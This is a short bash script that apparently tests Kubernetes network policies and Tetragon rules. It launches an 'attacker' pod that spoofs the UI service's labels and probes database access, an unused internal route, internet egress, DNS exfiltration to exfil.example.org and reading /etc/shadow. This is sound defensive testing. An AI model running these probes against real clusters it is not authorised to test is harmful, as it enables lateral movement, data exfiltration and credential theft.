#!/bin/bash

NS=${NAMESPACE:-retail-store}
DB_HOST=carts-dynamodb
DB_PORT=8000
OTHER_URL=http://orders/orders # UI never calls

CURRENT_PHASE=$(kubectl get pod attacker -n "$NS" -o jsonpath='{.status.phase}' 2>/dev/null || true)
if [ -n "$CURRENT_PHASE" ] && [ "$CURRENT_PHASE" != "Running" ]; then
    kubectl delete pod attacker -n "$NS" --wait=true >/dev/null 2>&1
fi

kubectl get pod attacker -n "$NS" >/dev/null 2>&1 || kubectl run attacker -n "$NS" \
    --image=nicolaka/netshoot --restart=Never \
    --labels="app.kubernetes.io/name=ui,app.kubernetes.io/component=service" -- sleep 3600
kubectl wait -n "$NS" --for=condition=Ready pod/attacker --timeout=120s

probe() {
    if kubectl exec -n "$NS" attacker -- sh -c "$2" >/dev/null 2>&1; then
        echo "OPEN $1"; else echo "BLOCKED $1"; fi
}

probe "A1 cart database" "nc -z -w 3 $DB_HOST $DB_PORT" # Connect to cart DB (T1210) -> BLOCKED with L3/4
probe "A2 unrelated route" "curl -sf $OTHER_URL" # Call a service UI never used (T1046) -> BLOCKED with L7 (Since /topology remains so we still need ui - orders connection)
probe "A3 internet egress" "curl -m 5 -sI https://example.com" # Reach the Internet for exfil (T1048) -> BLOCKED with L3/4
probe "A4 DNS exfiltration" "dig x\$(date +%s).exfil.example.org | grep -qE 'status: (NOERROR|NXDOMAIN)'" # Send data out inside DNS queries -> BLOCKED with FQDN
probe "A5 read /etc/shadow" "cat /etc/shadow" # Read a sensitive file in the container (T1552) -> BLOCKED by Tetragon
